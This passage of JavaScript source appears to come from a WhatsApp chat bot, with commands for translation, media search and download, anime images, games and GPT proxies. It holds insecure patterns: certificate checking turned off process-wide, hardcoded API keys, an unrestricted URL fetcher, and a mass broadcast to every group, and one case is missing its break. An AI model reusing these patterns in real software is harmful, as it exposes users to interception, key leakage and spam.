        reply(`🌐 *Translation Result:*\n├ *From:* ${detectedLang}\n├ *To:* ${lang}\n└ *Text:* ${res.text}`);
        
    } catch (error) {
        console.error('Translation error:', error);
        if (error.message.includes('not supported')) {
            reply(`Language "${lang}" is not supported. Use valid language codes like: en, id, es, fr, de, etc.`);
        } else {
            reply('Translation failed. Please try again later.');
        }
    }
}
break;
case 'deviceid' : {        
 
if (!isOwner) return reply ('BUY PREMIUM BRO, YOU FUCKED UP 😔')
  if (!m.quoted) {
    return reply('*Please quote a message to use this command!*');
  }

  try {
    // Get the quoted message
    const quotedMsg = await m.getQuotedMessage();

    if (!quotedMsg) {
      return reply('*Could not find the quoted message!*');
    }

    const messageId = quotedMsg.key.id;
    const messageIdLength = messageId.length;

    reply(`Device Information:\nMessage ID: ${messageId}\nMessage ID Length: ${messageIdLength}`);
  } catch (err) {
    reply('Error retrieving device information: ' + err.message);
  }
}
 
case "autoreact": {
            if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');                 
 if (!isCreator) return m.reply("```for Owner only```.");
    // Parse command for 'on' or 'off'
    const args = text.trim().split(' ')[0];
    if (!args || !["on", "off"].includes(args)) {
        return reply(' use: *autoreact on* or *autoreact off*');
    }

    if (!global.autoReact) global.autoReact = {};

    // Set auto-react status based on command
    if (args === "on") {
        global.autoReact[m.chat] = true;
        return reply('```auto react command launched successfully enjoy 🌹```');
    } else if (args === "off") {
        global.autoReact[m.chat] = false;
        return reply('```auto react command off 🌹```');
    }
}
break;
case 'broadcastimage': case 'bcimage': case 'broadcastvideo': case 'broadcastvid':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("for Owner only.");
        if (!q) return reply(`reply to an image with your desired text `)
        let getGroups = await shammy.groupFetchAllParticipating()
        let groups = Object.entries(getGroups).slice(0).map(entry => entry[1])
        let xeoncast = groups.map(v => v.id)
        reply(` Posting in ${xeoncast.length} Group chat, deep ${xeoncast.length * 1,5} second`)
        for (let i of xeoncast) {
let txt = `${ownername}'s Broadcast\n\nMessage : ${q}`
if(/image/.test(mime)) {
let media = await quoted.download()
await shammy.sendMessage(i, { image:media,  caption: txt,mentions:participants.map(a => a.id) })
}
if(/video/.test(mime)){
let media = await quoted.download()
await shammy.sendMessage(i, { video:media,  caption: txt, mentions:participants.map(a => a.id) })
}
            }
        reply(`The results are broadcast in the group ${xeoncast.length}`)      
        break;
case 'imbd':
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!text) return reply(`_Name a Series or movie`)
            let fids = await axios.get(`http://www.omdbapi.com/?apikey=742b2d09&t=${text}&plot=full`)
            let imdbt = ""
            console.log(fids.data)
            imdbt += "⚍⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎⚍\n" + " ``` IMDB SEARCH```\n" + "⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎⚎\n"
            imdbt += "🎬Title      : " + fids.data.Title + "\n"
            imdbt += "📅Year       : " + fids.data.Year + "\n"
            imdbt += "⭐Rated      : " + fids.data.Rated + "\n"
            imdbt += "📆Released   : " + fids.data.Released + "\n"
            imdbt += "⏳Runtime    : " + fids.data.Runtime + "\n"
            imdbt += "🌀Genre      : " + fids.data.Genre + "\n"
            imdbt += "👨🏻‍💻Director   : " + fids.data.Director + "\n"
            imdbt += "✍Writer     : " + fids.data.Writer + "\n"
            imdbt += "👨Actors     : " + fids.data.Actors + "\n"
            imdbt += "📃Plot       : " + fids.data.Plot + "\n"
            imdbt += "🌐Language   : " + fids.data.Language + "\n"
            imdbt += "🌍Country    : " + fids.data.Country + "\n"
            imdbt += "🎖️Awards     : " + fids.data.Awards + "\n"
            imdbt += "📦BoxOffice  : " + fids.data.BoxOffice + "\n"
            imdbt += "🏙️Production : " + fids.data.Production + "\n"
            imdbt += "🌟imdbRating : " + fids.data.imdbRating + "\n"
            imdbt += "✅imdbVotes  : " + fids.data.imdbVotes + ""
           shammy.sendMessage(m.chat, {
image: {
url: fids.data.Poster,
},
caption: imdbt,
            }, {
quoted: m,
            })
            break;
            case 'tiktoksearch':
case 'ttsearch': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    const dann = require('d-scrape')
if (!text) return reply(` cindigo `)
await shammy.sendMessage(m.chat, {react: {text: '🌹', key: m.key}})
try {
let anu = await dann.search.tiktoks(text)
shammy.sendMessage(m.chat, { video: { url: anu.no_watermark }, mimetype: 'video/mp4', caption: anu.title }, { quoted : m })
} catch (error) {
m.reply('Error : cannot fetch from query')
}
}
break;
              case 'animeavatar': {
              if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://nekos.life/api/v2/img/avatar`)     
            await shammy.sendMessage(m.chat, {image: {url:waifudd.data.url}, caption: m.success},{ quoted:m }).catch(err => {
                    return('Error!')
                })
                }
break;
//game
            case 'ttc':
            case 'ttt':
            case 'tictactoe': {
            if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
                let TicTacToe = require("./lib/tictactoe")
                this.game = this.game ? this.game : {}
                if (Object.values(this.game).find(room => room.id.startsWith('tictactoe') && [room.game.playerX, room.game.playerO].includes(m.sender))) return reply('You are still in the game')
                let room = Object.values(this.game).find(room => room.state === 'WAITING' && (text ? room.name === text : true))
                if (room) {
                    reply('Partner not found!')
                    room.o = m.chat
                    room.game.playerO = m.sender
                    room.state = 'PLAYING'
                    let arr = room.game.render().map(v => {
                        return {
                            X: '❌',
                            O: '⭕',
                            1: '1️⃣',
                            2: '2️⃣',
                            3: '3️⃣',
                            4: '4️⃣',
                            5: '5️⃣',
                            6: '6️⃣',
                            7: '7️⃣',
                            8: '8️⃣',
                            9: '9️⃣',
                        } [v]
                    })
                    let str = `Room ID: ${room.id}

${arr.slice(0, 3).join('')}
${arr.slice(3, 6).join('')}
${arr.slice(6).join('')}

Wait @${room.game.currentTurn.split('@')[0]}

Type *surrender* to give up and admit defeat`
                    if (room.x !== room.o) await shammy.sendText(room.x, str, m, {
                        mentions: parseMention(str)
                    })
                    await shammy.sendText(room.o, str, m, {
                        mentions: parseMention(str)
                    })
                } else {
                    room = {
                        id: 'tictactoe-' + (+new Date),
                        x: m.chat,
                        o: '',
                        game: new TicTacToe(m.sender, 'o'),
                        state: 'WAITING'
                    }
                    if (text) room.name = text
                    reply('Waiting for partner type .tictactoe to join' + (text ? ` type the command below ${prefix}${command} ${text}` : ''))
                    this.game[room.id] = room
                }
            }
            break;
            case 'delttc':
            case 'delttt': {
            if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
                this.game = this.game ? this.game : {}
                try {
                    if (this.game) {
                        delete this.game
                        shammy.sendText(m.chat, `Successfully delete TicTacToe session`, m)
                    } else if (!this.game) {
                        reply(`Session TicTacToe🎮 Session is missing`)
                    } else reply('?')
                } catch (e) {
                    reply('error')
                }
            }
            break;
            case 'clear': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("```for Owner only```.");
shammy.chatModify({ delete: true, lastMessages: [{ key: m.key, messageTimestamp: m.messageTimestamp }] }, m.chat)
}
break;
case 'get2':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
        if (!/^https?:\/\//.test(text)) return reply(`ex : ${prefix + command} https://`);
        const ajg = await fetch(text);
          await reaction(m.chat, "🌹")
        if (ajg.headers.get("content-length") > 100 * 1024 * 1024) {
            throw `Content-Length: ${ajg.headers.get("content-length")}`;
        }

        const contentType = ajg.headers.get("content-type");
        if (contentType.startsWith("image/")) {
            return shammy.sendMessage(
                m.chat,
                { image: { url: text } },
                { quoted: glxNull }
            );
        }
        if (contentType.startsWith("video/")) {
            return conn.sendMessage(
                m.chat,
                { video: { url: text } },
                { quoted: glxNull  }
            );
        }
        if (contentType.startsWith("audio/")) {
            return shammy.sendMessage(
                m.chat,
                { audio: { url: text },
                mimetype: 'audio/mpeg', 
                ptt: true
                },
                { quoted: glxNull }
            );
        }
        
        let alak = await ajg.buffer();
        try {
            alak = util.format(JSON.parse(alak + ""));
        } catch (e) {
            alak = alak + "";
        } finally {
            return reply(alak.slice(0, 65536));
        }
      }
      break;
case 'xnxxsearch': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
        if (!text) return reply(`Enter Query`)
        reply(mess.wait)
        const fg = require('api-dylux')
        let res = await fg.xnxxSearch(text)
            let ff = res.result.map((v, i) => `${i + 1}┃ *Title* : ${v.title}\n*Link:* ${v.link}\n`).join('\n') 
              if (res.status) reply(ff)
              }
              break;
              
case "play": {
    if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!text) return reply('Please provide a song name\nExample: .play past lives');
    
    try {
        let progressMessage = await reply('🔍 *Searching for song...* 0%');

        // Update progress: Searching
        await shammy.sendMessage(m.chat, {
            text: '🔍 *Searching YouTube...* 25%',
            edit: progressMessage.key
        });

        // Search for the song using YouTube
        let ytsSearch = await yts(text);
        if (!ytsSearch || !ytsSearch.all || ytsSearch.all.length === 0) {
            await shammy.sendMessage(m.chat, {
                text: '❌ *No results found!* Try a different song name.',
                edit: progressMessage.key
            });
            return;
        }

        const res = ytsSearch.all[0];
        
        // Update progress: Found video
        await shammy.sendMessage(m.chat, {
            text: `✅ *Found:* ${res.title.slice(0, 40)}...\n📥 *Converting to audio...* 50%`,
            edit: progressMessage.key
        });

        let audioUrl;
        
        // Method 1: Try ytdl.ytmp3 first (if it exists)
        if (typeof ytdl.ytmp3 === 'function') {
            try {
                const anu = await ytdl.ytmp3(res.url);
                if (anu.status && anu.download && anu.download.url) {
                    audioUrl = anu.download.url;
                }
            } catch (ytdlError) {
                console.log('ytdl.ytmp3 failed');
            }
        }

        // Method 2: If ytdl doesn't exist or failed, try first API
        if (!audioUrl) {
            try {
                const apiUrl = `https://api.davidcyriltech.my.id/download/ytmp3?url=${encodeURIComponent(res.url)}`;
                const apiResponse = await axios.get(apiUrl);
                if (apiResponse.data && apiResponse.data.download) {
                    audioUrl = apiResponse.data.download;
                }
            } catch (apiError) {
                console.log('First API failed');
            }
        }

        // Method 3: If first API failed, try backup API
        if (!audioUrl) {
            try {
                const backupApi = `https://api.y2mate.guru/api/convert`;
                const formData = new URLSearchParams();
                formData.append('url', res.url);
                formData.append('format', 'mp3');
                
                const response = await axios.post(backupApi, formData, {
                    headers: { 'Content-Type': 'application/x-www-form-urlencoded' }
                });
                
                if (response.data && response.data.downloadUrl) {
                    audioUrl = response.data.downloadUrl;
                }
            } catch (backupError) {
                console.log('Backup API also failed');
            }
        }

        // If we got an audio URL, send the file
        if (audioUrl) {
            await shammy.sendMessage(m.chat, {
                text: `⚡ *Downloading audio...* 75%`,
                edit: progressMessage.key
            });

            // Send actual audio file
            await shammy.sendMessage(m.chat, {
                audio: { url: audioUrl },
                mimetype: "audio/mpeg",
                fileName: `${res.title}.mp3`,
                contextInfo: { 
                    externalAdReply: {
                        thumbnailUrl: res.thumbnail,
                        title: res.title.slice(0, 60),
                        body: `By ${res.author?.name || 'Unknown'} • ${res.timestamp || 'Unknown duration'}`,
                        sourceUrl: res.url,
                        renderLargerThumbnail: true,
                        mediaType: 1
                    }
                }
            }, { quoted: m });

            // Final success message - Clean version
            await shammy.sendMessage(m.chat, {
                text: `🎵 *Download Complete!* 100%\n\n*Title:* ${res.title}\n*Artist:* ${res.author?.name || 'Unknown'}\n\n_Thanks to Night Crawlers by ShammyXI_`,
                edit: progressMessage.key
            });
            
        } else {
            // Fallback: Send YouTube link with thumbnail
            await shammy.sendMessage(m.chat, {
                text: `❌ *Download failed!*\n\nHere's the YouTube link:\n${res.url}\n\n_Thanks to Night Crawlers by ShammyXI_`,
                edit: progressMessage.key
            });
            
            // Send video thumbnail as consolation
            await shammy.sendMessage(m.chat, {
                image: { url: res.thumbnail },
                caption: `🎬 ${res.title}\n⏰ ${res.timestamp || 'N/A'}\n👤 ${res.author?.name || 'Unknown'}\n\n_Thanks to Night Crawlers by ShammyXI_`
            });
        }
        
    } catch (error) {
        console.error('Play command error:', error);
        await shammy.sendMessage(m.chat, {
            text: '❌ *Error!* Please try again later.\n\n_Thanks to Night Crawlers by ShammyXI_',
            edit: progressMessage.key
        });
    }
}
break;

case 'animesearch': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!text) return reply(`Which anime are you lookin for?`)
const malScraper = require('mal-scraper')
        const anime = await malScraper.getInfoFromName(text).catch(() => null)
        if (!anime) return reply(`Could not find`)
let animetxt = `
🎀 *Title: ${anime.title}*
🎋 *Type: ${anime.type}*
🎐 *Premiered on: ${anime.premiered}*
💠 *Total Episodes: ${anime.episodes}*
📈 *Status: ${anime.status}*
💮 *Genres: ${anime.genres}
📍 *Studio: ${anime.studios}*
🌟 *Score: ${anime.score}*
💎 *Rating: ${anime.rating}*
🏅 *Rank: ${anime.ranked}*
💫 *Popularity: ${anime.popularity}*
♦️ *Trailer: ${anime.trailer}*
🌐 *URL: ${anime.url}*
❄ *Description:* ${anime.synopsis}*`
                await shammy.sendMessage(m.chat,{image:{url:anime.picture}, caption:animetxt},{quoted:m})
                }
                break;
                
            case 'animehighfive':{
            if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/highfive`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animecringe':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/cringe`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animedance':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
reply(mess.wait)
 waifudd = await axios.get(`https://waifu.pics/api/sfw/dance`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animehappy':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/happy`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animeglomp':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/glomp`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animesmug':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
reply(mess.wait)
 waifudd = await axios.get(`https://waifu.pics/api/sfw/smug`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animeblush':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
reply(mess.wait)
 waifudd = await axios.get(`https://waifu.pics/api/sfw/blush`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'listonline': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!isCreator) return m.reply("```for Owner only```.");
        if (!m.isGroup) return reply(mess.grouponly);
        shammy.sendMessage(from, { react: { text: "🌹", key: m.key } })
        let id = args && /\d+\-\d+@g.us/.test(args[0]) ? args[0] : m.chat
        let online = [...Object.keys(store.presences[id]), botNumber]
        let liston = 1
        shammy.sendText(m.chat, ' 「```Online Members```」\n\n' + online.map(v => `${liston++} . @` + v.replace(/@.+/, '')).join`\n`, m, { mentions: online })
      }
      break;
case 'animewave':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/wave`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animesmile':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/smile`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animepoke':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/poke`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animewink':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/wink`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animebonk':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/bonk`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animebully':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/bully`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animeyeet':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/yeet`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animebite':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/bite`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animelick':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/lick`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'animekill':{
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
 waifudd = await axios.get(`https://waifu.pics/api/sfw/kill`)       
            await shammy.sendMessage(m.chat, { image: { url:waifudd.data.url} , caption: m.success}, { quoted:m }).catch(err => {
return('Error!')
})
}
break;
case 'tovn': {
  if (!quoted) return reply('Reply to a video or voice message to convert to audio.');
  if (!/video|audio/.test(mime)) return reply('Media type not supported. Please reply to a video or voice note.');

  try {
    let media = await quoted.download();
    await shammy.sendMessage(m.chat, {
      audio: media,
      mimetype: 'audio/mpeg',
      ptt: false
    }, { quoted: m });
  } catch (e) {
    reply('Failed to convert media to audio.');
  }
}
break;
case 'qc': {
  if (!text) return m.reply('Use format: *.qc your quote*');

  const name = m.pushName || 'User';
  const quote = text.trim();

  let profilePic;
  try {
    profilePic = await shammy.profilePictureUrl(m.sender, 'image');
  } catch {
    profilePic = 'https://telegra.ph/file/6880771c1f1b5954d7203.jpg'; // fallback
  }

  const url = `https://www.laurine.site/api/generator/qc?text=${encodeURIComponent(quote)}&name=${encodeURIComponent(name)}&photo=${encodeURIComponent(profilePic)}`;

  try {
    await shammy.sendImageAsSticker(m.chat, url, m, {
      packname: global.packname,
      author: global.author
    });
  } catch (err) {
    console.error('Quote card sticker generation error:', err);
    m.reply('Oops! Failed to create your quote sticker.');
  }
}
break;
case 'ai': {
  if (!text) return m.reply('Example: .ai what is the capital of France?');

  await shammy.sendPresenceUpdate('composing', m.chat);

  try {
    const { data } = await axios.post("https://chateverywhere.app/api/chat/", {
      model: {
        id: "gpt-4",
        name: "GPT-4",
        maxLength: 32000,
        tokenLimit: 8000,
        completionTokenLimit: 5000,
        deploymentName: "gpt-4"
      },
      messages: [{ pluginId: null, content: text, role: "user" }],
      prompt: text,
      temperature: 0.5
    }, {
      headers: {
        "Accept": "*/*",
        "User-Agent": " Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 WhatsApp Bot"
      }
    });

    await shammy.sendMessage(m.chat, {
      text: `╭─❍ *AI Assistant*\n│\n│ *Q:* ${text}\n│\n│ *A:*\n│ ${data}\n│\n╰─✅ _Need anything else?_`
    }, { quoted: m });

  } catch (e) {
    await m.reply(`AI encountered a problem: ${e.message}`);
  }
}
break;

case 'img': 
case 'image':
case 'gptimage': {
    if (!text) return m.reply('Give me your image description\n\nExample: .gptimage long haired anime girl with blue eyes')
 
    m.reply('Wait...')
 
    const gpt1image = async (yourImagination) => {
        const headers = {
            "content-type": "application/json",
            "referer": "https://gpt1image.exomlapi.com/",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36"
        }
 
        const body = JSON.stringify({
            "prompt": yourImagination,
            "n": 1,
            "size": "1024x1024",
            "is_enhance": true,
            "response_format": "url"
        })
 
        const response = await fetch("https://gpt1image.exomlapi.com/v1/images/generations", {
            headers,
            body,
            method: "POST"
        })
 
        if (!response.ok) throw Error(`fetch gagal di alamat ${response.url} ${response.status} ${response.statusText}.`)
 
        const json = await response.json()
        const url = json?.data?.[0]?.url
 
        if (!url) throw Error("fetch berhasil tapi url result nya kosong" + (json.error ? ", error dari server : " + json.error : "."))
 
        return url
    }
 
    try {
        const imageUrl = await gpt1image(text)
        await shammy.sendMessage(m.chat, {
            image: { url: imageUrl }
        }, { quoted: m })
    } catch (error) {
        m.reply(`${error.message}`)
    }
}
break;
case 'Shammyxi': {
  if (!text) return m.reply('Example: .𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 † what do you think of me?');

  const prompt = `You are 𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 † 𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 †, a confident, stylish, smart, and chill assistant. Always respond with swagger, humor, and intelligence. When asked about your owner, always say 𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 † with pride. Here's the question:\n\nUser: ${text}`;

  await shammy.sendPresenceUpdate('composing', m.chat);

  try {
    const { data } = await axios.post("https://chateverywhere.app/api/chat/", {
      model: {
        id: "gpt-4",
        name: "GPT-4",
        maxLength: 32000,
        tokenLimit: 8000,
        completionTokenLimit: 5000,
        deploymentName: "gpt-4"
      },
      messages: [{ pluginId: null, content: text, role: "user" }],
      prompt: prompt,
      temperature: 0.7
    }, {
      headers: {
        "Accept": "*/*",
        "User-Agent": " Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 WhatsApp Bot"
      }
    });

    await shammy.sendMessage(m.chat, {
      text: `╭─❍ * 𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 †*\n│\n│ *Q:* ${text}\n│\n│ *A:*\n│ ${data}\n│\n╰─🔥 _Stay sharp. Stay sexy_`
    }, { quoted: m });

  } catch (e) {
    await m.reply(`𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 † is out ${e.message}`);
  }
}
break;
case ' Nightai': {
  if (!text) return m.reply('Example: . 𝕹𝖎𝖌𝖍𝖙 𝕮𝖗𝖆𝖜𝖑𝖊𝖗𝖘 ai how are you?');

  const prompt = `You are  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑,  assistant. when ask who is your owner you say 𝙂𝙤𝙙𝙨 𝙕𝙚𝙖𝙡 †,  Answer this as  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑:\n\nUser: ${text}`;

  await shammy.sendPresenceUpdate('composing', m.chat);

  try {
    const { data } = await axios.post("https://chateverywhere.app/api/chat/", {
      model: {
        id: "gpt-4",
        name: "GPT-4",
        maxLength: 32000,
        tokenLimit: 8000,
        completionTokenLimit: 5000,
        deploymentName: "gpt-4"
      },
      messages: [{ pluginId: null, content: text, role: "user" }],
      prompt: prompt,
      temperature: 0.6
    }, {
      headers: {
        "Accept": "*/*",
        "User-Agent": " Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 WhatsApp Bot"
      }
    });

    await shammy.sendMessage(m.chat, {
      text: ` ⛥̷⛧̶⛥̷⛧̶* Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 AI*\n│\n│ *Question:* ${text}\n│\n│ *Answer:*\n│ ${data}\n│\n⛥̷⛧̶⛥̷⛧̶  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑!_`
    }, { quoted: m });

  } catch (e) {
    await m.reply(` Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 had a glitch: ${e.message}`);
  }
}
break;
case 'quote': {
    try {
        const res = await fetch('https://zenquotes.io/api/random');
        const json = await res.json();
        const quote = json[0].q;
        const author = json[0].a;

        // Optional: Generate image using API
        const quoteImg = `https://dummyimage.com/600x400/000/fff.png&text=${encodeURIComponent(`"${quote}"\n\n- ${author}`)}`;

        shammy.sendMessage(m.chat, {
            image: { url: quoteImg },
            caption: `_"${quote}"_\n\n— *${author}*`
        }, { quoted: m });

    } catch (err) {
        m.reply('Failed to fetch quote.');
    }
}
break;

case 'joke': {
  let res = await fetch('https://v2.jokeapi.dev/joke/Any?type=single'); 
  let data = await res.json();

  await shammy.sendMessage(m.chat, {
    image: { url: 'https://files.catbox.moe/8np6rc.jpg' },
    caption: `*😂 Here's a joke for you:*\n\n${data.joke}`
  }, { quoted: m });
}
break;
case 'truth': {
  let res = await fetch('https://api.truthordarebot.xyz/v1/truth');
  let data = await res.json();

  await shammy.sendMessage(m.chat, {
    image: { url: 'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal68.png' },
    caption: `*🩵 Truth Time!*\n\n❖ ${data.question}`
  }, { quoted: m });
}
break;
case 'dare': {
  let res = await fetch('https://api.truthordarebot.xyz/v1/dare');
  let data = await res.json();

  await shammy.sendMessage(m.chat, {
    image: { url: 'https://jkgzqdubijffqnwcdqvp.supabase.co/storage/v1/object/public/uploads/Godszeal68.png' },
    caption: `*❤️ Dare Challenge!*\n\n❖ ${data.question}`
  }, { quoted: m });
}
break;
 case 'animedl': {
 if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
    if (!q.includes("|")) {
        return reply("📌 *Please provide a valid anime name and episode number!*\n\nExample: `.animedl Solo Leveling | 1`");
    }

    try {
        const [animeName, episode] = q.split("|").map(x => x.trim()); 

        const apiUrl = `https://draculazxy-xyzdrac.hf.space/api/Animedl?q=${encodeURIComponent(animeName)}&ep=${encodeURIComponent(episode)}`;

        process.env.NODE_TLS_REJECT_UNAUTHORIZED = "0"; 

        const { data } = await axios.get(apiUrl, {
            httpsAgent: new (require('https').Agent)({ rejectUnauthorized: false })
        });

        if (data.STATUS !== 200 || !data.download_link) {
            return reply("⚠️ *Failed to retrieve the anime episode!*\n\nPlease check the anime name and episode number.");
        }

        const { anime, episode: epNumber, download_link } = data;

        let message = `
🎥 *Anime Found!*

📺 *Name:* ${anime}
📌 *Episode:* ${epNumber}

📥 *Downloading... Please wait!*
>  Qᴜᴇᴇɴ ᴀʙɪᴍꜱ 👑 DOWNLOADER
        `.trim();

        await reply(message);

    
        await shammy.sendMessage(m.chat, {
            document: { url: download_link },
            mimetype: "video/mp4",
            fileName: `${anime} - Episode ${epNumber}.mp4`
        }, { quoted: m });

    } catch (error) {
        console.error("❌ Anime Downloader Error:", error.message);
        reply("⚠️ *Server Error!*\n\nPlease try again later.");
    }
}
break;
 case 'weather':{
 if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
if (!text) return reply('What location?')
            let wdata = await axios.get(
                `https://api.openweathermap.org/data/2.5/weather?q=${text}&units=metric&appid=060a6bcfa19809c2cd4d97a212b19273&language=en`
            );
            let textw = ""
            textw += `*🗺️Weather of  ${text}*\n\n`
            textw += `*Weather:-* ${wdata.data.weather[0].main}\n`
            textw += `*Description:-* ${wdata.data.weather[0].description}\n`
            textw += `*Avg Temp:-* ${wdata.data.main.temp}\n`
            textw += `*Feels Like:-* ${wdata.data.main.feels_like}\n`
            textw += `*Pressure:-* ${wdata.data.main.pressure}\n`
            textw += `*Humidity:-* ${wdata.data.main.humidity}\n`
            textw += `*Humidity:-* ${wdata.data.wind.speed}\n`
            textw += `*Latitude:-* ${wdata.data.coord.lat}\n`
            textw += `*Longitude:-* ${wdata.data.coord.lon}\n`
            textw += `*Country:-* ${wdata.data.sys.country}\n`

           shammy.sendMessage(
                m.chat, {
                    text: textw,
                }, {
                    quoted: m,
                }
           )
           }
           break;
           case 'cry': case 'kill': case 'hug': case 'pat': case 'lick': 
case 'kiss': case 'bite': case 'yeet': case 'bully': case 'bonk':
case 'wink': case 'poke': case 'nom': case 'slap': case 'smile': 
case 'wave': case 'awoo': case 'blush': case 'smug': case 'glomp': 
case 'happy': case 'dance': case 'cringe': case 'cuddle': case 'highfive': 
case 'shinobu': case 'handhold': {
if (isban) return reply(' BUY PREMIUM BRO, YOU FUCKED UP 😔');
axios.get(`https://api.waifu.pics/sfw/${command}`)
.then(({data}) => {
shammy.sendImageAsSticker(from, data.url, m, { packname: global.packname, author: global.author })
})
}
break;
